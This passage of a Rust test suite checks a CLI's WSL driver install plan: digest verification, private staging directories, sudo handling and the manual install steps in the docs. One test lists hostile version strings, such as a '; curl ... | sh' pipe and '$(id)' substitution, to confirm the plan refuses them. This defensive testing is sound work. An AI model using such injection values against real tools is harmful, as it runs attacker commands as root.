            env.set("ROCM_CLI_ROCDXG_VERSION", "9.9.9");
            env.set(ROCDXG_ALLOW_UNVERIFIED_ENV, affirmative);

            let plan = wsl_rocdxg_driver_plan(PrivilegeEscalation::Sudo);
            assert!(
                plan.supported,
                "{ROCDXG_ALLOW_UNVERIFIED_ENV}={affirmative:?} was not honoured"
            );
        }
    }

    #[test]
    fn wsl_rocdxg_refuses_a_version_that_could_escape_the_shell() {
        // `ROCM_CLI_ROCDXG_VERSION` is interpolated into commands executed via
        // `sh -c` after `apt-get update` has primed the sudo credential cache,
        // so a `;` in it would start a second, attacker-chosen command running
        // as root. The plan must refuse rather than quote its way out.
        for hostile in [
            "1.2.0; curl http://example.invalid/x | sh",
            "1.2.0 && id",
            "$(id)",
            "1.2.0`id`",
            "../../etc/passwd",
            "1.2.0\nid",
            "1.2.0 ",
        ] {
            let mut env = scoped_rocdxg_env();
            env.set("ROCM_CLI_ROCDXG_VERSION", hostile);
            // An opt-out must not buy past the version check either.
            env.set(ROCDXG_ALLOW_UNVERIFIED_ENV, "1");

            let plan = wsl_rocdxg_driver_plan(PrivilegeEscalation::Sudo);
            assert!(!plan.supported, "accepted hostile version {hostile:?}");
            assert!(
                plan.commands.is_empty(),
                "built commands from hostile version {hostile:?}"
            );
            // The refused value is echoed back in the plan a human reads, so it
            // must not be able to forge lines there. Every line the renderer
            // emits after the header is indented, so an unindented one came
            // from the value.
            let rendered = render_driver_install_plan(&plan, false, false);
            for line in rendered.lines().skip(1) {
                assert!(
                    line.starts_with("  "),
                    "hostile version {hostile:?} forged plan line {line:?} in:\n{rendered}"
                );
            }
        }
    }

    #[test]
    fn wsl_rocdxg_plan_drops_sudo_when_already_root() {
        // Same reason the bare-metal plans take an escalation: containers and
        // minimal cloud images run as uid 0 with no `sudo` binary, where an
        // unconditional prefix kills every command before any driver work.
        let _env = scoped_rocdxg_env();
        let plan = wsl_rocdxg_driver_plan(PrivilegeEscalation::AlreadyRoot);
        let joined = plan.execution_commands().join("\n");
        assert!(!joined.contains("sudo "), "{joined}");
        assert!(
            joined.contains(&format!("apt-get install -y '{ROCDXG_STAGING_DIR}/")),
            "{joined}"
        );
        // And it must not demand a binary it no longer uses.
        assert!(!joined.contains("command -v sudo"), "{joined}");
        assert!(
            !plan
                .preflight_checks
                .iter()
                .any(|check| check.contains("`sudo` command is available")),
            "{:?}",
            plan.preflight_checks
        );
    }

    /// The SHA-256 of `path` as `sha256sum` prints it, so the ROCDXG tests
    /// compare against the same tool the plan runs.
    #[cfg(unix)]
    fn sha256sum_of(path: &Path) -> String {
        let out = std::process::Command::new("sha256sum")
            .arg(path)
            .output()
            .expect("sha256sum runs");
        assert!(out.status.success());
        String::from_utf8(out.stdout)
            .expect("utf8")
            .split_whitespace()
            .next()
            .expect("digest field")
            .to_owned()
    }

    /// Runs the digest step the plan actually generates, rather than asserting
    /// that it contains some substrings.
    ///
    /// The step this exercises is the trust anchor for a root install, and the
    /// executable self-test that used to cover it was deleted along with
    /// `scripts/wsl_setup_rocdxg.sh`. Substring assertions would let a quoting,
    /// field-order or newline regression in the `printf | sha256sum -c -`
    /// fragment ship green, so the generated command is pinned whole with
    /// `assert_eq!` and then executed — with only the two values it embeds
    /// redirected at a test payload, so the quoting, spacing and field order
    /// under test are production's rather than a replica's.
    ///
    /// Field order in particular is invisible to a `starts_with`/`ends_with`
    /// pair: `sha256sum -c -` reads `DIGEST  FILENAME`, so emitting the path
    /// first breaks every real WSL install while still starting with
    /// `printf '%s  %s\n' '` and ending with `' | sha256sum -c -`.
    #[cfg(unix)]
    #[test]
    fn wsl_rocdxg_generated_digest_step_accepts_only_the_matching_file() {
        use std::process::Command;

        let _env = scoped_rocdxg_env();
        let plan = wsl_rocdxg_driver_plan(PrivilegeEscalation::Sudo);
        let version = plan.repo_version_expr.clone();
        let pinned = ROCDXG_PINNED_DIGESTS
            .iter()
            .find_map(|(pinned_version, digest)| {
                (*pinned_version == version.as_str()).then_some(*digest)
            })
            .expect("the default version is pinned");
        let deb_path = format!("{ROCDXG_STAGING_DIR}/rocdxg-roct_{version}_amd64.deb");
        let generated = plan
            .execution_commands()
            .into_iter()
            .find(|c| c.contains("sha256sum -c -"))
            .expect("plan verifies the download");

        // Whole-string, not `contains`: the digest has to come first and the
        // two fields have to be separated by exactly the two spaces
        // `sha256sum -c -` expects.
        assert_eq!(
            generated,
            format!("printf '%s  %s\\n' '{pinned}' '{deb_path}' | sha256sum -c -")
        );

        let (root, _paths) = test_paths("wsl-rocdxg-digest");
        fs::create_dir_all(&root).expect("test root");
        let payload = root.join(format!("rocdxg-roct_{version}_amd64.deb"));
        fs::write(&payload, b"pretend this is a .deb\n").expect("write payload");

        let good = sha256sum_of(&payload);

        // The command under test is the generated one; the only edits are the
        // digest being checked and the path being checked, so a regression in
        // how the fragment is built reaches `sh` here instead of being masked
        // by a replica built to the test's own idea of the right shape.
        let step = |digest: &str| -> bool {
            let command = generated
                .replace(pinned, digest)
                .replace(&deb_path, &payload.display().to_string());
            Command::new("sh")
                .arg("-c")
                .arg(&command)
                .output()
                .expect("sh runs")
                .status
                .success()
        };

        assert!(step(&good), "the matching digest must pass");
        assert!(
            !step(&"0".repeat(64)),
            "a mismatched digest must fail the step"
        );
        assert!(!step("deadbeef"), "a malformed digest must fail the step");
        assert!(!step(""), "an empty digest must fail the step");

        let _ = fs::remove_dir_all(&root);
    }

    /// Runs the plan's generated Execute steps, each as its own `sh -c` exactly
    /// as `run_driver_shell_command` does, against stand-ins for `sudo`,
    /// `curl`, `install`, `apt-get` and `ldconfig`.
    ///
    /// The private-staging step depends on shell state (the `mktemp -d` name)
    /// never having to cross from one step to the next, which only executing
    /// the steps separately can show. The `curl` stand-in refuses to run under
    /// `sudo` and refuses any `--output` that is not in a 0700 directory
    /// directly under `$TMPDIR`, and records that directory so the test can
    /// check it is gone afterwards — so a plan that downloaded as root, or
    /// straight into the staging directory, fails here. Only the root-only
    /// staging path and the digest are redirected; every other byte of each
    /// command is production's.
    #[cfg(unix)]
    #[test]
    fn wsl_rocdxg_generated_steps_install_exactly_the_verified_file() {
        use std::os::unix::fs::PermissionsExt;
        use std::process::Command;

        let _env = scoped_rocdxg_env();
        let plan = wsl_rocdxg_driver_plan(PrivilegeEscalation::Sudo);
        let pinned = ROCDXG_PINNED_DIGESTS
            .iter()
            .find_map(|(version, digest)| (*version == plan.repo_version_expr).then_some(*digest))
            .expect("the default version is pinned");

        let (root, _paths) = test_paths("wsl-rocdxg-staging");
        let bin = root.join("bin");
        let tmp = root.join("tmp");
        let staging_parent = root.join("var-cache-rocm-cli");
        let log = root.join("apt.log");
        let download_dirs = root.join("download-dirs.log");
        // While this file exists the `apt-get` stand-in fails the install.
        let apt_fails = root.join("apt-fails");
        let installed_copy = root.join("installed.deb");
        let served = root.join("served.deb");
        for dir in [&bin, &tmp] {
            fs::create_dir_all(dir).expect("test dir");
        }
        let shim = |name: &str, body: &str| {
            let path = bin.join(name);
            fs::write(&path, format!("#!/bin/sh\n{body}\n")).expect("write shim");
            fs::set_permissions(&path, fs::Permissions::from_mode(0o755)).expect("chmod shim");
        };
        // Not root here, so `sudo` just runs the command — marking it, so the
        // `curl` stand-in can tell it was elevated — and `install` drops the
        // ownership flags it could not honour; everything else is real.
        shim("sudo", "ROCDXG_TEST_UNDER_SUDO=1 exec \"$@\"");
        shim(
            "install",
            "args=''\nwhile [ $# -gt 0 ]; do\n  case \"$1\" in\n    -o|-g) shift 2 ;;\n    *) args=\"$args '$1'\"; shift ;;\n  esac\ndone\neval \"exec /usr/bin/install $args\"",
        );
        shim(
            "curl",
            &[
                r#"[ -z "$ROCDXG_TEST_UNDER_SUDO" ] || { echo 'curl ran under sudo' >&2; exit 1; }"#,
                "while [ $# -gt 0 ]; do",
                r#"  if [ "$1" = --output ]; then"#,
                r#"    d="$(dirname "$2")""#,
                r#"    [ "$(dirname "$d")" = "$TMPDIR" ] || { echo "download not in a private directory: $2" >&2; exit 1; }"#,
                r#"    [ "$(stat -c %a "$d")" = 700 ] || { echo "download directory is not 0700: $d" >&2; exit 1; }"#,
                &format!(r#"    echo "$d" >> '{}'"#, download_dirs.display()),
                &format!(r#"    cp '{}' "$2"; exit $?"#, served.display()),
                "  fi",
                "  shift",
                "done",
                "exit 1",
            ]
            .join("\n"),
        );
        shim(
            "apt-get",
            &format!(
                "for last; do :; done\necho \"$last\" >> '{}'\n[ ! -e '{}' ] || exit 100\ncp \"$last\" '{}'",
                log.display(),
                apt_fails.display(),
                installed_copy.display()
            ),
        );
        shim("ldconfig", "exit 0");

        let run_plan = |payload: &[u8], digest: &str| -> bool {
            fs::write(&served, payload).expect("write payload");
            let _ = fs::remove_file(&log);
            let path = format!(
                "{}:{}",
                bin.display(),
                std::env::var("PATH").unwrap_or_default()
            );
            plan.commands
                .iter()
                .filter(|c| c.phase == DriverCommandPhase::Execute)
                .all(|c| {
                    let command = c
                        .command
                        .replace(ROCDXG_STAGING_PARENT, &staging_parent.display().to_string())
                        .replace(pinned, digest);
                    Command::new("sh")
                        .arg("-c")
                        .arg(&command)
                        .env("PATH", &path)
                        .env("TMPDIR", &tmp)
                        .stdin(Stdio::null())
                        .output()
                        .expect("sh runs")
                        .status
                        .success()
                })
        };
        // The same substitution `run_plan` makes in each command.
        let staging_dir = PathBuf::from(
            ROCDXG_STAGING_DIR
                .replace(ROCDXG_STAGING_PARENT, &staging_parent.display().to_string()),
        );
        // Both staging directories already exist with a mode anyone can write,
        // as a stale or tampered leftover would, so the 0755 asserted below
        // has to come from the plan resetting each of them rather than from
        // `install -d` creating them under the default umask.
        for dir in [&staging_parent, &staging_dir] {
            fs::create_dir_all(dir).expect("pre-existing staging dir");
            fs::set_permissions(dir, fs::Permissions::from_mode(0o777))
                .expect("loosen pre-existing staging dir");
        }
        let genuine = b"genuine package\n";
        let genuine_digest = {
            let file = root.join("digest-input");
            fs::write(&file, genuine).expect("write digest input");
            sha256sum_of(&file)
        };
        assert!(
            run_plan(genuine, &genuine_digest),
            "a genuine package must install"
        );
        let staged = staging_dir.join(format!("rocdxg-roct_{}_amd64.deb", plan.repo_version_expr));
        assert_eq!(
            fs::read_to_string(&log).expect("apt-get ran").trim(),
            staged.display().to_string(),
            "apt-get must install the staged copy"
        );
        assert_eq!(fs::read(&installed_copy).expect("installed"), genuine);
        assert!(
            !staged.exists(),
            "the staged package is removed after install"
        );
        // Ownership needs root and is pinned as a string elsewhere; the mode
        // is what `install -d -m 0755` resets here too, from the 0777 both
        // directories started with.
        for dir in [&staging_parent, &staging_dir] {
            assert_eq!(
                fs::metadata(dir).expect("staging dir").permissions().mode() & 0o777,
                0o755,
                "{} must be writable only by its owner",
                dir.display()
            );
        }
        let recorded = fs::read_to_string(&download_dirs).expect("curl ran");
        let recorded: Vec<&str> = recorded.lines().collect();
        assert_eq!(
            recorded.len(),
            1,
            "exactly one download, into a private directory: {recorded:?}"
        );
        assert!(
            !Path::new(recorded[0]).exists(),
            "the private download directory is removed"
        );
        assert_eq!(fs::read_dir(&tmp).expect("tmp").count(), 0);

        // A download that does not match stops the plan before apt-get.
        assert!(!run_plan(b"tampered\n", &genuine_digest));
        assert!(
            !log.exists(),
            "apt-get must not run after a digest mismatch"
        );
        assert_eq!(fs::read_dir(&tmp).expect("tmp").count(), 0);
        // The plan stops at the failing step, so the rejected package stays
        // in the root-only directory; the next run replaces it.
        assert_eq!(
            fs::read(&staged).expect("a package the check rejected stays staged"),
            b"tampered\n"
        );

        // The same holds when `apt-get` itself fails the install.
        fs::write(&apt_fails, b"").expect("apt-get failure marker");
        assert!(
            !run_plan(genuine, &genuine_digest),
            "an apt-get failure must fail the plan"
        );
        assert_eq!(
            fs::read_to_string(&log).expect("apt-get ran").trim(),
            staged.display().to_string()
        );
        assert_eq!(
            fs::read(&staged).expect("a package apt-get rejected stays staged"),
            genuine
        );
        assert_eq!(fs::read_dir(&tmp).expect("tmp").count(), 0);

        // And the next run replaces what was left and cleans up after itself.
        fs::remove_file(&apt_fails).expect("clear apt-get failure marker");
        fs::write(&staged, b"left over\n").expect("leftover staged package");
        let _ = fs::remove_file(&installed_copy);
        assert!(
            run_plan(genuine, &genuine_digest),
            "a run after a failed one must install"
        );
        assert_eq!(fs::read(&installed_copy).expect("installed"), genuine);
        assert!(!staged.exists());

        let _ = fs::remove_dir_all(&root);
    }

    /// The manual steps in `docs/wsl.md`, from the `ROCDXG_DEB=` line to the
    /// end of that fenced block, with the version, digest and staging root
    /// filled in for the test.
    #[cfg(unix)]
    fn wsl_doc_manual_rocdxg_block(digest: &str, staging_root: &Path) -> String {
        // Read at run time rather than embedded with `include_str!`: the
        // embedded-data ASCII contract would then cover this doc, whose
        // licence header is not ASCII.
        let doc =
            fs::read_to_string(Path::new(env!("CARGO_MANIFEST_DIR")).join("../../docs/wsl.md"))
                .expect("read docs/wsl.md");
        let start = doc
            .find("ROCDXG_DEB=\"rocdxg-roct_")
            .expect("docs/wsl.md has the manual ROCDXG steps");
        let end = start
            + doc[start..]
                .find("\n```")
                .expect("the manual ROCDXG block is fenced");
        format!(
            "ROCDXG_VERSION=1.0\nROCDXG_SHA256={digest}\n{}\n",
            doc[start..end].replace(ROCDXG_STAGING_PARENT, &staging_root.display().to_string())
        )
    }

    /// The manual steps are pasted into a shell, where a failed line does not
    /// stop the next. Every step up to `ldconfig` is therefore one `&&` chain:
    /// a download that fails must stop the block before the digest check, or a
    /// copy an earlier run left staged passes that check and is reinstalled as
    /// though this run had downloaded it. The private download directory is
    /// removed either way, and the block's exit status is the chain's, so a
    /// failed install is not reported as success.
    #[cfg(unix)]
    #[test]
    fn wsl_doc_manual_steps_stop_before_the_check_when_the_download_fails() {
        use std::os::unix::fs::PermissionsExt;
        use std::process::Command;

        let (root, _paths) = test_paths("wsl-doc-rocdxg-manual");
        let bin = root.join("bin");
        let tmp = root.join("tmp");
        let stage_root = root.join("var-cache-rocm-cli");
        let apt_log = root.join("apt.log");
        let served = root.join("served.deb");
        for dir in [&bin, &tmp] {
            fs::create_dir_all(dir).expect("test dir");
        }
        let shim = |name: &str, body: &str| {
            let path = bin.join(name);
            fs::write(&path, format!("#!/bin/sh\n{body}\n")).expect("write shim");
            fs::set_permissions(&path, fs::Permissions::from_mode(0o755)).expect("chmod shim");
        };
        // Not root here: `sudo` just runs the command, and `install` drops the
        // ownership flags it could not honour.
        shim("sudo", "exec \"$@\"");
        shim(
            "install",
            "args=''\nwhile [ $# -gt 0 ]; do\n  case \"$1\" in\n    -o|-g) shift 2 ;;\n    *) args=\"$args '$1'\"; shift ;;\n  esac\ndone\neval \"exec /usr/bin/install $args\"",
        );
        // Fails while `$CURL_FAILS` is set, else serves `served.deb`.
        shim(
            "curl",
            &format!(
                "[ -z \"$CURL_FAILS\" ] || exit 22\nwhile [ $# -gt 0 ]; do\n  [ \"$1\" = -o ] && cp '{}' \"$2\"\n  shift\ndone",
                served.display()
            ),
        );
        // Records each install, and fails it while `$APT_FAILS` is set.
        shim(
            "apt",
            &format!(
                "echo \"$*\" >> '{}'\n[ -z \"$APT_FAILS\" ] || exit 100",
                apt_log.display()
            ),
        );
        shim("ldconfig", "exit 0");

        fs::write(&served, b"genuine package\n").expect("served package");
        let block = wsl_doc_manual_rocdxg_block(&sha256sum_of(&served), &stage_root);
        let staged = stage_root.join("rocdxg").join("rocdxg-roct_1.0_amd64.deb");
        let path = format!(
            "{}:{}",
            bin.display(),
            std::env::var("PATH").unwrap_or_default()
        );
        let run_block = |curl_fails: bool, apt_fails: bool| -> bool {
            let mut command = Command::new("sh");
            command
                .arg("-c")
                .arg(&block)
                .env("PATH", &path)
                .env("TMPDIR", &tmp)
                .stdin(Stdio::null());
            if curl_fails {
                command.env("CURL_FAILS", "1");
            }
            if apt_fails {
                command.env("APT_FAILS", "1");
            }
            command.output().expect("sh runs").status.success()
        };

        // A copy that passed the check on an earlier run is still staged, and
        // this run's download fails: nothing may be installed.
        fs::create_dir_all(staged.parent().expect("staging dir")).expect("staging dir");
        fs::copy(&served, &staged).expect("leftover staged copy");
        assert!(
            !run_block(true, false),
            "a failed download must fail the block, not report success"
        );
        assert!(
            !apt_log.exists(),
            "a failed download must stop the block before the check and the install:\n{block}"
        );
        assert_eq!(
            fs::read_dir(&tmp).expect("tmp").count(),
            0,
            "the private download directory is removed after a failed download"
        );

        // A failure at the end of the chain fails the block too, and still
        // removes the private download directory.
        assert!(
            !run_block(false, true),
            "a failed install must fail the block, not report success"
        );
        assert_eq!(fs::read_dir(&tmp).expect("tmp").count(), 0);
        fs::remove_file(&apt_log).expect("clear apt log");

        // A good download installs the staged copy once and cleans up.
        assert!(run_block(false, false), "a good download must succeed");
        assert_eq!(
            fs::read_to_string(&apt_log).expect("apt ran").trim(),
            format!("install -y {}", staged.display())
        );
        assert!(
            !staged.exists(),
            "the staged package is removed after install"
        );
        assert_eq!(fs::read_dir(&tmp).expect("tmp").count(), 0);

        let _ = fs::remove_dir_all(&root);
    }

    #[test]
    fn wsl_rocdxg_version_is_overridable_and_reaches_every_reference() {
        // One resolved value drives the archive name, the release tag and the
        // download path, so an override cannot leave a URL pointing at the
        // default. The value is resolved at plan-build time rather than left as
        // a `${VAR:-default}` template, so the plan the user reviews names the
        // build the install will actually fetch.
        let mut env = scoped_rocdxg_env();

        let plan = wsl_rocdxg_driver_plan(PrivilegeEscalation::Sudo);
        assert_eq!(plan.repo_version_expr, "1.2.2");
        let commands = plan.execution_commands().join("\n");
        // The version is resolved here, not deferred to the shell: the plan the
        // user approves has to name the build the install will actually fetch.
        // No `${...}` expansion survives into the commands at all — the digest
        // is resolved at plan-build time too, which
        // `wsl_rocdxg_download_is_verified_against_a_pinned_digest_by_default`
        // asserts by name.
        assert!(
            !commands.contains("ROCM_CLI_ROCDXG_VERSION"),
            "version must be resolved at plan-build time, not left as a shell template:\n{commands}"
        );
        let occurrences = commands.matches("1.2.2").count();
        assert!(
            occurrences >= 3,
            "version should drive the deb name, the tag and the path; saw {occurrences}"
        );

        // An override has to reach every one of those references, including the
        // release URL — the bug this guards is a URL left on the default. The
        // digest comes along because an unpinned version is refused outright;
        // see `wsl_rocdxg_refuses_a_version_whose_digest_is_unknown`.
        env.set("ROCM_CLI_ROCDXG_VERSION", "9.9.9");
        env.set(ROCDXG_SHA256_ENV, &"b".repeat(64));
        let overridden = wsl_rocdxg_driver_plan(PrivilegeEscalation::Sudo);
        assert_eq!(overridden.repo_version_expr, "9.9.9");
        let commands = overridden.execution_commands().join("\n");
        assert!(
            commands.contains("rocdxg-roct_9.9.9_amd64.deb"),
            "{commands}"
        );
        assert!(
            commands.contains(
                "https://github.com/ROCm/librocdxg/releases/download/v9.9.9/rocdxg-roct_9.9.9_amd64.deb"
            ),
            "{commands}"
        );
        assert!(
            !commands.contains("1.2.2"),
            "override left a reference on the default version:\n{commands}"
        );
    }
}
